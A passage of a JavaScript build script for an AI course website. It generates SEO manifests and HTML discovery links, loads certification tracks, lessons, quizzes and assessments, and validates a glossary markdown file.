  return `lesson?path=${encodeURIComponent(lessonPathValue)}`;
}

function canonicalCertificationUrl(trackId) {
  return `${SITE_ORIGIN}/certification?id=${encodeURIComponent(trackId)}`;
}

function certificationHref(trackId) {
  return `certification?id=${encodeURIComponent(trackId)}`;
}

function lessonLink(entry) {
  return entry ? {
    path: entry.path,
    title: entry.title,
    canonicalUrl: entry.canonicalUrl,
  } : null;
}

function disambiguateDuplicateSeoTitles(entries) {
  const entriesByTitle = new Map();
  for (const entry of entries) {
    const matches = entriesByTitle.get(entry.seoTitle) || [];
    matches.push(entry);
    entriesByTitle.set(entry.seoTitle, matches);
  }
  for (const matches of entriesByTitle.values()) {
    if (matches.length < 2) continue;
    for (const entry of matches) {
      const qualifier = entry.context.kind === 'course'
        ? entry.context.phaseName
        : entry.context.programName;
      entry.seoTitle = seoTitleFor(`${entry.title} - ${qualifier}`);
    }
    if (new Set(matches.map(entry => entry.seoTitle)).size !== matches.length) {
      throw new Error(`Could not disambiguate duplicate SEO title: ${matches[0].title}`);
    }
  }
}

function buildSeoManifests(phases, certifications, learningPaths = []) {
  const learningPathIdsByLesson = new Map();
  for (const learningPath of learningPaths) {
    for (const lesson of (learningPath.lessons || []).concat(learningPath.optionalLessons || [])) {
      if (!lesson || !lesson.path) continue;
      const ids = learningPathIdsByLesson.get(lesson.path) || [];
      if (!ids.includes(learningPath.id)) ids.push(learningPath.id);
      learningPathIdsByLesson.set(lesson.path, ids);
    }
  }
  const fromTrackIdsByLesson = new Map();
  for (const track of certifications.tracks || []) {
    for (const lesson of track.lessons || []) {
      if (!lesson || !lesson.path || lesson.path.startsWith('certifications/')) continue;
      const ids = fromTrackIdsByLesson.get(lesson.path) || [];
      if (!ids.includes(track.id)) ids.push(track.id);
      fromTrackIdsByLesson.set(lesson.path, ids);
    }
  }

  const courseEntries = [];
  for (const phase of phases) {
    for (const lesson of phase.lessons) {
      const relPath = lessonPath(lesson.url);
      if (!relPath) continue;
      const docPath = path.join(REPO_ROOT, relPath, 'docs', 'en.md');
      if (!fs.existsSync(docPath)) continue;
      const docSeoResult = lessonDocumentSeo(fs.readFileSync(docPath, 'utf8'), lesson.name);
      const { sourceWordCount, descriptionSourceLength, ...docSeo } = docSeoResult;
      if (sourceWordCount >= 180 && wordCount(docSeo.excerpt) < 180) {
        throw new Error(`SEO lesson ${relPath} has enough prose but an excerpt shorter than 180 words`);
      }
      if (descriptionSourceLength >= 120 && docSeo.description.length < 120) {
        throw new Error(`SEO lesson ${relPath} has enough prose but a description shorter than 120 characters`);
      }
      courseEntries.push({
        path: relPath,
        ...docSeo,
        context: {
          kind: 'course',
          phaseId: phase.id,
          phaseName: phase.name,
          type: lesson.type || '',
          languages: lesson.lang || '',
        },
        previous: null,
        next: null,
        learningPathIds: (learningPathIdsByLesson.get(relPath) || []).slice().sort(),
        fromTrackIds: (fromTrackIdsByLesson.get(relPath) || []).slice().sort(),
        sourceUrl: githubSourceUrl(relPath),
        canonicalUrl: canonicalLessonUrl(relPath),
      });
    }
  }
  for (let index = 0; index < courseEntries.length; index++) {
    courseEntries[index].previous = lessonLink(courseEntries[index - 1]);
    courseEntries[index].next = lessonLink(courseEntries[index + 1]);
  }

  const certificationEntries = [];
  const certificationEntryByPath = new Map();
  for (const lesson of Object.values(certifications.lessonsByPath || {}).sort((a, b) => a.path.localeCompare(b.path))) {
    const docSeoResult = lessonDocumentSeo(lesson.markdown, lesson.name);
    const { sourceWordCount, descriptionSourceLength, ...docSeo } = docSeoResult;
    if (sourceWordCount >= 180 && wordCount(docSeo.excerpt) < 180) {
      throw new Error(`SEO lesson ${lesson.path} has enough prose but an excerpt shorter than 180 words`);
    }
    if (descriptionSourceLength >= 120 && docSeo.description.length < 120) {
      throw new Error(`SEO lesson ${lesson.path} has enough prose but a description shorter than 120 characters`);
    }
    const entry = {
      path: lesson.path,
      ...docSeo,
      context: {
        kind: 'certification',
        programId: certifications.program && certifications.program.id || '',
        programName: certifications.program && certifications.program.name || '',
        trackIds: Array.isArray(lesson.trackIds) ? lesson.trackIds.slice() : [],
        type: lesson.type || '',
        languages: lesson.languages || '',
      },
      previous: null,
      next: null,
      navigationByTrack: {},
      learningPathIds: [],
      fromTrackIds: [],
      sourceUrl: githubSourceUrl(lesson.path),
      canonicalUrl: canonicalLessonUrl(lesson.path),
    };
    certificationEntries.push(entry);
    certificationEntryByPath.set(entry.path, entry);
  }
  const certificationRouteAssigned = new Set();
  for (const track of certifications.tracks || []) {
    const route = (track.lessons || [])
      .map(ref => certificationEntryByPath.get(ref && ref.path))
      .filter(Boolean);
    for (let index = 0; index < route.length; index++) {
      const entry = route[index];
      const navigation = {
        previous: lessonLink(route[index - 1]),
        next: lessonLink(route[index + 1]),
      };
      entry.navigationByTrack[track.id] = navigation;
      if (!certificationRouteAssigned.has(entry.path)) {
        entry.previous = navigation.previous;
        entry.next = navigation.next;
        certificationRouteAssigned.add(entry.path);
      }
    }
  }

  for (const entry of certificationEntries) {
    const expectedTrackIds = [...new Set(entry.context.trackIds)].sort();
    const emittedTrackIds = Object.keys(entry.navigationByTrack).sort();
    if (JSON.stringify(expectedTrackIds) !== JSON.stringify(emittedTrackIds)) {
      throw new Error(`Certification navigation coverage mismatch for ${entry.path}`);
    }
  }

  const allEntries = courseEntries.concat(certificationEntries)
    .sort((a, b) => a.path.localeCompare(b.path));
  disambiguateDuplicateSeoTitles(allEntries);
  const lessons = Object.fromEntries(allEntries.map(entry => [entry.path, entry]));
  const certificationTrackIds = (certifications.tracks || [])
    .map(track => track && track.id)
    .filter(Boolean)
    .sort();
  const lessonManifest = { version: SEO_MANIFEST_VERSION, certificationTrackIds, lessons };

  const lessonByPath = new Map(allEntries.map(entry => [entry.path, entry]));
  const tracks = {};
  for (const track of certifications.tracks || []) {
    const title = normalizeWhitespace(track.credential || track.title || track.shortName || track.id);
    const audience = normalizeWhitespace(track.audience || '');
    const trackProse = [
      track.summary,
      audience,
      ...(track.recommendedExperience || []),
      ...(track.domains || []).flatMap(domain => [domain.name, ...(domain.objectives || [])]),
    ].filter(Boolean);
    const { description } = descriptionFromParts(title, [track.summary, audience]);
    const excerpt = truncateWords(trackProse.join(' '), 220);
    const trackLessons = (track.lessons || []).map(ref => {
      const lesson = lessonByPath.get(ref && ref.path);
      return lesson ? lessonLink(lesson) : null;
    }).filter(Boolean);
    tracks[track.id] = {
      id: track.id,
      title,
      seoTitle: seoTitleFor(title),
      description,
      excerpt,
      canonicalUrl: canonicalCertificationUrl(track.id),
      sourceUrl: githubSourceUrl(`certifications/claude/tracks/${track.slug}.json`, 'blob'),
      lessons: trackLessons,
    };
  }
  const certificationManifest = { version: SEO_MANIFEST_VERSION, tracks };

  const readableDocs = collectMarkdownFiles(path.join(REPO_ROOT, 'phases'), [])
    .concat(collectMarkdownFiles(path.join(REPO_ROOT, 'certifications', 'claude', 'lessons'), []))
    .filter(file => file.endsWith(`${path.sep}docs${path.sep}en.md`))
    .map(file => path.relative(REPO_ROOT, path.dirname(path.dirname(file))).split(path.sep).join('/'))
    .sort();
  const emittedPaths = Object.keys(lessons).sort();
  if (JSON.stringify(readableDocs) !== JSON.stringify(emittedPaths)) {
    const emitted = new Set(emittedPaths);
    const readable = new Set(readableDocs);
    const missing = readableDocs.filter(value => !emitted.has(value));
    const extra = emittedPaths.filter(value => !readable.has(value));
    throw new Error(`SEO lesson coverage mismatch. Missing: ${missing.join(', ') || 'none'}. Extra: ${extra.join(', ') || 'none'}.`);
  }
  const canonicals = new Set();
  const seoTitles = new Set();
  for (const entry of Object.values(lessons)) {
    for (const field of ['path', 'title', 'seoTitle', 'description', 'excerpt', 'sourceUrl', 'canonicalUrl']) {
    if (!entry[field]) throw new Error(`SEO lesson ${entry.path || '(unknown)'} is missing ${field}`);
    }
    if (entry.seoTitle.length > 60) throw new Error(`SEO lesson ${entry.path} title exceeds 60 characters`);
    if (seoTitles.has(entry.seoTitle)) throw new Error(`Duplicate SEO lesson title: ${entry.seoTitle}`);
    seoTitles.add(entry.seoTitle);
    if (entry.description.length > 160) throw new Error(`SEO lesson ${entry.path} description exceeds 160 characters`);
    if (wordCount(entry.excerpt) > 220) throw new Error(`SEO lesson ${entry.path} excerpt exceeds 220 words`);
    if (canonicals.has(entry.canonicalUrl)) throw new Error(`Duplicate lesson canonical URL: ${entry.canonicalUrl}`);
    canonicals.add(entry.canonicalUrl);
  }
  const trackEntries = Object.values(tracks);
  const configuredTrackIds = (certifications.tracks || []).map(track => track.id);
  if (configuredTrackIds.length === 0) throw new Error('Expected at least one certification SEO track');
  if (new Set(configuredTrackIds).size !== configuredTrackIds.length) {
    throw new Error('Certification SEO track ids must be unique');
  }
  if (trackEntries.length !== configuredTrackIds.length) {
    throw new Error(`Expected ${configuredTrackIds.length} certification SEO tracks, found ${trackEntries.length}`);
  }
  for (const field of ['title', 'description', 'excerpt', 'canonicalUrl']) {
    if (new Set(trackEntries.map(entry => entry[field])).size !== trackEntries.length) {
      throw new Error(`Certification SEO tracks need unique ${field} values`);
    }
  }
  for (const entry of trackEntries) {
    if (entry.seoTitle.length > 60) throw new Error(`Certification SEO track ${entry.id} title exceeds 60 characters`);
    if (entry.description.length > 160) throw new Error(`Certification SEO track ${entry.id} description exceeds 160 characters`);
    if (wordCount(entry.excerpt) > 220) throw new Error(`Certification SEO track ${entry.id} excerpt exceeds 220 words`);
  }

  return { lessonManifest, certificationManifest };
}

function htmlEscape(value) {
  return String(value == null ? '' : value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function renderCatalogDiscovery(phases, lessonManifest) {
  const rows = [];
  for (const phase of phases) {
    for (const lesson of phase.lessons) {
      const relPath = lessonPath(lesson.url);
      const seo = relPath && lessonManifest.lessons[relPath];
      if (!seo) continue;
      rows.push(
        `            <tr data-generated-discovery="lesson">` +
        `<td>${htmlEscape(String(phase.id).padStart(2, '0'))}</td>` +
        `<td><a href="${htmlEscape(lessonHref(relPath))}">${htmlEscape(seo.title)}</a></td>` +
        `<td>${htmlEscape(lesson.type || '')}</td>` +
        `<td>${htmlEscape(lesson.lang || '')}</td>` +
        `<td>${htmlEscape(lesson.status || '')}</td></tr>`
      );
    }
  }
  return rows.join('\n');
}

function renderCertificationDiscovery(certifications, certificationManifest) {
  return (certifications.tracks || []).map(track => {
    const seo = certificationManifest.tracks[track.id];
    if (!seo) return '';
    const links = seo.lessons.map(lesson =>
      `              <li><a href="${htmlEscape(lessonHref(lesson.path))}">${htmlEscape(lesson.title)}</a></li>`
    ).join('\n');
    return `        <article class="cert-track-card" data-generated-discovery="certification">\n` +
      `          <h3><a href="${htmlEscape(certificationHref(track.id))}">${htmlEscape(seo.title)}</a></h3>\n` +
      `          <p>${htmlEscape(seo.description)}</p>\n` +
      `          <ul aria-label="${htmlEscape(seo.title)} lessons">\n${links}\n          </ul>\n` +
      `        </article>`;
  }).filter(Boolean).join('\n');
}

function replaceGeneratedDiscovery(filePath, startMarker, endMarker, content) {
  const source = fs.readFileSync(filePath, 'utf8');
  const pattern = new RegExp(`${escapeRegExp(startMarker)}[\\s\\S]*?${escapeRegExp(endMarker)}`);
  if (!pattern.test(source)) throw new Error(`${path.basename(filePath)} is missing generated discovery markers`);
  const updated = source.replace(pattern, `${startMarker}\n${content}\n          ${endMarker}`);
  fs.writeFileSync(filePath, updated, 'utf8');
}

function writeSeoArtifacts(phases, certifications, learningPaths) {
  const manifests = buildSeoManifests(phases, certifications, learningPaths);
  fs.writeFileSync(LESSON_SEO_OUTPUT_PATH, JSON.stringify(manifests.lessonManifest, null, 2) + '\n', 'utf8');
  fs.writeFileSync(CERTIFICATION_SEO_OUTPUT_PATH, JSON.stringify(manifests.certificationManifest, null, 2) + '\n', 'utf8');
  replaceGeneratedDiscovery(
    path.join(__dirname, 'catalog.html'),
    CATALOG_DISCOVERY_START,
    CATALOG_DISCOVERY_END,
    renderCatalogDiscovery(phases, manifests.lessonManifest)
  );
  replaceGeneratedDiscovery(
    path.join(__dirname, 'certifications.html'),
    CERTIFICATION_DISCOVERY_START,
    CERTIFICATION_DISCOVERY_END,
    renderCertificationDiscovery(certifications, manifests.certificationManifest)
  );
  console.log(`   wrote lesson-seo.json (${Object.keys(manifests.lessonManifest.lessons).length} lessons)`);
  console.log(`   wrote certification-seo.json (${Object.keys(manifests.certificationManifest.tracks).length} tracks)`);
  console.log('   refreshed no-JavaScript catalog discovery links');
  return manifests;
}

// ─── Certification programs, tracks, lessons, and assessments ─────────
// Certifications are a curated overlay, not another curriculum phase. They
// deliberately live in their own generated data file so PHASES, README counts,
// the core catalog, and roadmap behavior cannot change when a track is added.
function readJson(filePath, label) {
  try {
    return JSON.parse(fs.readFileSync(filePath, 'utf8'));
  } catch (err) {
    throw new Error(`Could not read ${label || path.relative(REPO_ROOT, filePath)}: ${err.message}`);
  }
}

function safeRepoPath(relPath, baseDir) {
  if (!relPath || typeof relPath !== 'string') return null;
  const candidate = path.resolve(baseDir || REPO_ROOT, relPath);
  const rootWithSep = REPO_ROOT.endsWith(path.sep) ? REPO_ROOT : REPO_ROOT + path.sep;
  if (candidate !== REPO_ROOT && !candidate.startsWith(rootWithSep)) return null;
  return candidate;
}

function certificationDocMeta(markdown, fallbackName) {
  const result = {
    name: fallbackName || '',
    summary: '',
    keywords: '',
    type: 'Learn',
    languages: '',
    prerequisites: '',
    time: '',
  };
  const headings = [];
  for (const raw of String(markdown || '').split(/\r?\n/)) {
    const line = raw.trim();
    if (line.startsWith('# ') && !result.name) result.name = line.slice(2).trim();
    if (line.startsWith('# ')) result.name = line.slice(2).trim();
    if (!result.summary && line.startsWith('> ')) result.summary = line.slice(2).trim();
    if (line.startsWith('### ')) headings.push(line.slice(4).trim());
    const field = line.match(/^\*\*(Type|Languages|Prerequisites|Time):\*\*\s*(.+)$/i);
    if (field) {
      const key = field[1].toLowerCase();
      if (key === 'type') result.type = field[2].trim();
      else result[key] = field[2].trim();
    }
  }
  result.keywords = headings.filter(Boolean).join(' · ');
  if (result.summary.length > 180) result.summary = result.summary.slice(0, 177) + '…';
  return result;
}

function normalizeLessonRef(ref) {
  if (typeof ref === 'string') return { path: ref };
  if (!ref || typeof ref !== 'object') return null;
  return { ...ref };
}

function quizContentVersion(quiz) {
  if (!quiz) return null;
  return crypto.createHash('sha256').update(JSON.stringify(quiz)).digest('hex');
}

function trackDeclarationValue(declaration) {
  if (typeof declaration === 'string') return declaration;
  if (!declaration || typeof declaration !== 'object') return '';
  return declaration.id || declaration.slug || declaration.path || declaration.file || '';
}

function trackDeclarationIndex(program, track, file) {
  if (!Array.isArray(program.tracks)) return -1;
  return program.tracks.findIndex(declaration => {
    const value = trackDeclarationValue(declaration);
    if (!value) return false;
    const declaredFile = path.basename(value);
    const declaredSlug = path.basename(value, path.extname(value));
    return value === track.id ||
      value === track.slug ||
      declaredFile === file ||
      declaredSlug === track.slug;
  });
}

function assertCertificationTrackOrder(program, tracks) {
  const declaredTrackIds = Array.isArray(program.tracks) ? program.tracks : [];
  const emittedTrackIds = tracks.map(track => track.id);
  const matches = declaredTrackIds.length === emittedTrackIds.length &&
    declaredTrackIds.every((id, index) => id === emittedTrackIds[index]);
  if (!matches) {
    throw new Error(
      'Certification track order mismatch: program.json declares ' +
      JSON.stringify(declaredTrackIds) + ' but track manifests emit ' +
      JSON.stringify(emittedTrackIds)
    );
  }
}

function resolveAssessmentFile(programDir, assessmentPath) {
  if (!assessmentPath) return null;
  const fromRoot = safeRepoPath(assessmentPath, REPO_ROOT);
  if (fromRoot && fs.existsSync(fromRoot)) return fromRoot;
  const fromProgram = safeRepoPath(assessmentPath, programDir);
  if (fromProgram && fs.existsSync(fromProgram)) return fromProgram;
  return fromRoot || fromProgram;
}

function certificationLessonFiles(lessonDir, lessonRelPath, folderName) {
  const folderPath = path.join(lessonDir, folderName);
  if (!fs.existsSync(folderPath)) return [];

  const files = [];
  function collectFiles(currentDir, relativeDir) {
    const entries = fs.readdirSync(currentDir, { withFileTypes: true })
      .sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      const relativePath = relativeDir ? `${relativeDir}/${entry.name}` : entry.name;
      const fullPath = path.join(currentDir, entry.name);
      if (entry.isDirectory() && folderName === 'outputs') {
        collectFiles(fullPath, relativePath);
      } else if (entry.isFile()) {
        files.push({ fullPath, relativePath });
      }
    }
  }
  collectFiles(folderPath, '');

  return files.map(file => {
    const { fullPath, relativePath } = file;
    let description = '';
    if (folderName === 'outputs' && relativePath.endsWith('.md')) {
      try {
        const content = fs.readFileSync(fullPath, 'utf8');
        const meta = parseFrontmatter(content) || {};
        description = String(meta.description || '').trim();
        if (!description) {
          description = content.split(/\r?\n/)
            .map(line => line.trim())
            .find(line => line && !line.startsWith('#') && line !== '---') || '';
        }
      } catch (_) {}
    }
    return {
      name: relativePath,
      path: `${lessonRelPath}/${folderName}/${relativePath}`,
      size: fs.statSync(fullPath).size,
      description,
    };
  });
}

function parseCertifications() {
  const empty = { program: null, tracks: [], lessonsByPath: {}, assessmentsById: {} };
  if (!fs.existsSync(CERTIFICATIONS_PATH)) return empty;

  const programDirs = fs.readdirSync(CERTIFICATIONS_PATH, { withFileTypes: true })
    .filter(entry => entry.isDirectory())
    .map(entry => path.join(CERTIFICATIONS_PATH, entry.name))
    .filter(dir => fs.existsSync(path.join(dir, 'program.json')))
    .sort();
  if (!programDirs.length) return empty;

  // The site currently presents one certification program. Keep the generated
  // shape program-oriented so another provider can be added without touching
  // PHASES or changing reader behavior.
  const programDir = programDirs[0];
  const program = readJson(path.join(programDir, 'program.json'), 'certification program');
  const programSlug = program.slug || program.id || path.basename(programDir);
  const tracksDir = path.join(programDir, 'tracks');
  const trackFiles = fs.existsSync(tracksDir)
    ? fs.readdirSync(tracksDir).filter(file => file.endsWith('.json')).sort()
    : [];
  const trackEntries = trackFiles.map(file => {
    const track = readJson(path.join(tracksDir, file), `certification track ${file}`);
    track.id = track.id || `${programSlug}-${track.slug || path.basename(file, '.json')}`;
    track.slug = track.slug || path.basename(file, '.json');
    track.lessons = Array.isArray(track.lessons)
      ? track.lessons.map(normalizeLessonRef).filter(Boolean)
      : [];
    track.assessments = Array.isArray(track.assessments) ? track.assessments : [];
    return { file, track };
  });
  trackEntries.sort((a, b) => {
    const aIndex = trackDeclarationIndex(program, a.track, a.file);
    const bIndex = trackDeclarationIndex(program, b.track, b.file);
    if (aIndex !== -1 || bIndex !== -1) {
      if (aIndex === -1) return 1;
      if (bIndex === -1) return -1;
      if (aIndex !== bIndex) return aIndex - bIndex;
    }
    return a.file.localeCompare(b.file);
  });
  const tracks = trackEntries.map(entry => entry.track);
  assertCertificationTrackOrder(program, tracks);

  const lessonsByPath = {};
  const lessonsDir = path.join(programDir, 'lessons');
  if (fs.existsSync(lessonsDir)) {
    for (const entry of fs.readdirSync(lessonsDir, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
      if (!entry.isDirectory()) continue;
      const relPath = path.relative(REPO_ROOT, path.join(lessonsDir, entry.name)).split(path.sep).join('/');
      const docPath = path.join(lessonsDir, entry.name, 'docs', 'en.md');
      if (!fs.existsSync(docPath)) continue;
      const markdown = fs.readFileSync(docPath, 'utf8');
      const quizPath = path.join(lessonsDir, entry.name, 'quiz.json');
      const quiz = fs.existsSync(quizPath) ? readJson(quizPath, `${relPath}/quiz.json`) : null;
      const meta = certificationDocMeta(markdown, entry.name.replace(/^\d+-/, '').replace(/-/g, ' '));
      const lessonDir = path.join(lessonsDir, entry.name);
      lessonsByPath[relPath] = {
        path: relPath,
        slug: entry.name,
        name: meta.name,
        summary: meta.summary,
        keywords: meta.keywords,
        type: meta.type,
        languages: meta.languages,
        prerequisites: meta.prerequisites,
        time: meta.time,
        markdown,
        quiz,
        quizVersion: quizContentVersion(quiz),
        files: {
          code: certificationLessonFiles(lessonDir, relPath, 'code'),
          outputs: certificationLessonFiles(lessonDir, relPath, 'outputs'),
        },
        trackIds: [],
        domainsByTrack: {},
        rolesByTrack: {},
      };
    }
  }

  for (const track of tracks) {
    for (const ref of track.lessons) {
      const lesson = lessonsByPath[ref.path];
      if (!lesson) continue;
      if (!lesson.trackIds.includes(track.id)) lesson.trackIds.push(track.id);
      lesson.domainsByTrack[track.id] = Array.isArray(ref.domains) ? ref.domains : [];
      lesson.rolesByTrack[track.id] = ref.role || '';
    }
  }

  const assessmentsById = {};
  for (const track of tracks) {
    track.assessments = track.assessments.map((meta, index) => {
      const normalized = typeof meta === 'string' ? { path: meta } : { ...(meta || {}) };
      const assessmentLabel = normalized.id || normalized.title || `assessment ${index + 1}`;
      if (!normalized.path) {
        throw new Error(`Certification assessment "${assessmentLabel}" in track "${track.id}" must declare a source path`);
      }
      const assessmentFile = resolveAssessmentFile(programDir, normalized.path);
      if (!assessmentFile || !fs.existsSync(assessmentFile)) {
        throw new Error(`Missing certification assessment source for "${assessmentLabel}" in track "${track.id}": ${normalized.path}`);
      }
      const data = readJson(assessmentFile, normalized.path);
      const id = normalized.id || data.id || `${track.id}-${normalized.kind || data.kind || `assessment-${index + 1}`}`;
      const merged = {
        ...data,
        ...normalized,
        id,
        track: normalized.track || data.track || track.id,
        kind: normalized.kind || data.kind || 'practice',
        title: normalized.title || data.title || 'Practice assessment',
        timeLimitMinutes: Number(normalized.timeLimitMinutes || data.timeLimitMinutes || 0),
      };
      assessmentsById[id] = merged;
      return {
        id,
        path: normalized.path || '',
        kind: merged.kind,
        title: merged.title,
        timeLimitMinutes: merged.timeLimitMinutes,
        questionCount: Array.isArray(merged.questions) ? merged.questions.length : 0,
      };
    });
  }

  return { program, tracks, lessonsByPath, assessmentsById };
}

function writeCertificationData(certifications) {
  const output = `// Auto-generated by build.js from certifications/ — do not edit manually.\n` +
    `// Last built: ${new Date().toISOString()}\n\n` +
    `const CERTIFICATIONS = ${JSON.stringify(certifications, null, 2)};\n`;
  fs.writeFileSync(CERTIFICATION_OUTPUT_PATH, output, 'utf8');
  console.log(`   wrote certification-data.js (${certifications.tracks.length} tracks)`);
}

// ─── Parse glossary/terms.md ──────────────────────────────────────────
const GLOSSARY_CATEGORY_ORDER = [
  'Math & training',
  'Models & inference',
  'Data & representations',
  'Retrieval & generation',
  'Prompting & context',
  'Agents & tools',
  'Evaluation & safety',
  'AI-native development',
  'Infrastructure & serving',
  'Reliability & operations',
  'Security & governance',
  'Multimodal systems',
];

const GLOSSARY_CATEGORIES = new Set(GLOSSARY_CATEGORY_ORDER);

const GLOSSARY_FIELD_KEYS = new Map([
  ['Category', 'category'],
  ['What people say', 'says'],
  ['What it actually means', 'means'],
  ['Why it matters', 'whyItMatters'],
  ['In practice', 'example'],
  ['Common confusion', 'confusion'],
  ['Aliases', 'aliases'],
  ['Related terms', 'related'],
  ['Learn it', 'lessons'],
  ['Sources', 'sources'],
  ["Why it's called that", 'whyCalled'],
]);

function glossaryError(lineNumber, term, message) {
  const context = term ? ` (term "${term}")` : '';
  throw new Error(`glossary/terms.md:${lineNumber}${context}: ${message}`);
}

function glossarySlug(term) {
  return term
    .normalize('NFKD')
    .replace(/[\u0300-\u036f]/g, '')
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, '-')
    .replace(/^-+|-+$/g, '');
}

function glossaryLookupKey(value) {
  return String(value || '')
    .normalize('NFKD')
    .replace(/[\u0300-\u036f]/g, '')
    .toLocaleLowerCase('en-US')
    .trim()
    .replace(/\s+/g, ' ');
}

function glossaryList(value) {
  return value.split(/[,;]/).map(item => item.trim()).filter(Boolean);
}

function glossaryLinks(value, fieldLabel, lineNumber, term) {
  const links = [];
  let cursor = 0;

  while (cursor < value.length) {
    while (cursor < value.length && /[\s,;]/.test(value[cursor])) cursor++;
    if (cursor >= value.length) break;

    if (value[cursor] === '[') {
      const closeLabel = value.indexOf(']', cursor + 1);
      if (closeLabel === -1 || value[closeLabel + 1] !== '(') {
        glossaryError(lineNumber, term, `${fieldLabel} contains a malformed Markdown link`);
      }
      const label = value.slice(cursor + 1, closeLabel).trim();
      let depth = 1;
      let closeUrl = closeLabel + 2;
      for (; closeUrl < value.length && depth > 0; closeUrl++) {
        if (value[closeUrl] === '\\') {
          closeUrl++;
          continue;
        }
        if (value[closeUrl] === '(') depth++;
        if (value[closeUrl] === ')') depth--;
      }
      if (depth !== 0) {
        glossaryError(lineNumber, term, `${fieldLabel} contains a malformed Markdown link`);
      }
      const url = value.slice(closeLabel + 2, closeUrl - 1).trim();
      if (!label || !url) {
        glossaryError(lineNumber, term, `${fieldLabel} links need both a label and a URL`);
      }
      links.push({ label, url });
      cursor = closeUrl;
    } else {
      const nextSeparator = value.slice(cursor).search(/[,;]/);
      const end = nextSeparator === -1 ? value.length : cursor + nextSeparator;
      const item = value.slice(cursor, end).trim();
      if (/[\[\]]/.test(item)) {
        glossaryError(lineNumber, term, `${fieldLabel} contains a malformed Markdown link`);
      }
      if (item) {
        const isUrl = /^(?:https?:\/\/|\/|\.\.?\/)/.test(item);
        links.push({ label: item, url: isUrl ? item : '' });
      }
      cursor = end;
    }

    while (cursor < value.length && /\s/.test(value[cursor])) cursor++;
    if (cursor < value.length && value[cursor] !== ',' && value[cursor] !== ';') {
      glossaryError(lineNumber, term, `${fieldLabel} items must be separated by a comma or semicolon`);
    }
  }

  return links;
}

function parseGlossary(content) {
  const terms = [];
  let currentTerm = null;
  const seenTerms = new Map();
  const seenSlugs = new Map();
  const lines = content.split(/\r?\n/);

  function finishEntry() {
    if (!currentTerm) return;
    if (!currentTerm.category) {
      glossaryError(currentTerm.headerLine, currentTerm.term, 'missing required field "Category"');
    }
    if (!currentTerm.means) {
      glossaryError(currentTerm.headerLine, currentTerm.term, 'missing required field "What it actually means"');
    }
    const { headerLine, fields, ...entry } = currentTerm;
    terms.push(entry);
    currentTerm = null;
  }

  for (let index = 0; index < lines.length; index++) {
    const line = lines[index];
    const lineNumber = index + 1;
    if (/^###\s*$/.test(line)) glossaryError(lineNumber, '', 'term heading cannot be empty');
    const termMatch = line.match(/^###\s+(.+?)\s*$/);
    if (termMatch) {
      finishEntry();
      const term = termMatch[1].trim();
      const normalizedTerm = term.toLocaleLowerCase('en-US');
      if (seenTerms.has(normalizedTerm)) {
        glossaryError(lineNumber, term, `duplicate term; first declared on line ${seenTerms.get(normalizedTerm)}`);
      }
      const slug = glossarySlug(term);
      if (!slug) glossaryError(lineNumber, term, 'term must contain at least one letter or number');
      if (seenSlugs.has(slug)) {
        const first = seenSlugs.get(slug);
        glossaryError(lineNumber, term, `duplicate slug "${slug}"; first used by "${first.term}" on line ${first.line}`);
      }
      seenTerms.set(normalizedTerm, lineNumber);
      seenSlugs.set(slug, { term, line: lineNumber });
      const firstCharacter = term.normalize('NFKD').replace(/[\u0300-\u036f]/g, '').match(/[a-z0-9]/i);
      currentTerm = {
        term,
        slug,
        letter: firstCharacter ? firstCharacter[0].toUpperCase() : '#',
        category: '',
        says: '',
        means: '',
        whyItMatters: '',
        example: '',
        confusion: '',
        aliases: [],
        related: [],
        lessons: [],
        sources: [],
        whyCalled: '',
        headerLine: lineNumber,
        fields: new Set(),
      };
      continue;
    }

    // Alphabet headings end the previous entry but are not glossary terms.
    if (/^#{1,2}\s+/.test(line)) {
      finishEntry();
      continue;
    }

    const fieldMatch = line.match(/^\s*-\s+\*\*([^*]+):\*\*\s*(.*?)\s*$/);
    if (!currentTerm) {
      if (fieldMatch) glossaryError(lineNumber, '', `field "${fieldMatch[1].trim()}" appears before a term heading`);
      continue;
    }

    if (fieldMatch) {
      const label = fieldMatch[1].trim();
      const value = fieldMatch[2].trim();
      const key = GLOSSARY_FIELD_KEYS.get(label);
      if (!key) glossaryError(lineNumber, currentTerm.term, `unknown field "${label}"`);
      if (currentTerm.fields.has(label)) glossaryError(lineNumber, currentTerm.term, `duplicate field "${label}"`);
      if (!value) glossaryError(lineNumber, currentTerm.term, `field "${label}" cannot be empty`);
      currentTerm.fields.add(label);

      if (key === 'category') {
        if (!GLOSSARY_CATEGORIES.has(value)) {
          glossaryError(lineNumber, currentTerm.term, `unknown category "${value}"`);
        }
        currentTerm.category = value;
      } else if (key === 'aliases' || key === 'related') {
        const items = glossaryList(value);
        if (!items.length) glossaryError(lineNumber, currentTerm.term, `field "${label}" needs at least one item`);
        currentTerm[key] = items;
      } else if (key === 'lessons' || key === 'sources') {
        const links = glossaryLinks(value, label, lineNumber, currentTerm.term);
        if (!links.length) glossaryError(lineNumber, currentTerm.term, `field "${label}" needs at least one item`);
        if (links.some(link => !link.url)) {
          glossaryError(lineNumber, currentTerm.term, `field "${label}" requires a URL for every item`);
        }
        currentTerm[key] = links;
      } else if (key === 'says') {
        currentTerm.says = value.replace(/^"/, '').replace(/"$/, '').trim();
      } else {
        currentTerm[key] = value;
      }
      continue;
    }

    const trimmed = line.trim();
    if (trimmed && !trimmed.startsWith('<!--')) {
      glossaryError(lineNumber, currentTerm.term, 'expected a canonical bullet field or the next term heading');
    }
  }

  finishEntry();

  const lookupOwners = new Map();
  for (const entry of terms) {
    const key = glossaryLookupKey(entry.term);
    const existing = lookupOwners.get(key);
    if (existing) {
      const entryLine = seenTerms.get(entry.term.toLocaleLowerCase('en-US')) || 1;
      glossaryError(
        entryLine,
        entry.term,
        `normalized term collides with canonical term "${existing.label}" on term "${existing.entry.term}"`
      );
    }
    lookupOwners.set(key, { entry, label: entry.term, kind: 'term' });
  }
  for (const entry of terms) {
    const entryLine = seenTerms.get(entry.term.toLocaleLowerCase('en-US')) || 1;
    for (const alias of entry.aliases) {
      const key = glossaryLookupKey(alias);
      const existing = lookupOwners.get(key);
      if (existing) {
        const ownership = existing.entry === entry
          ? `duplicates its ${existing.kind} "${existing.label}"`
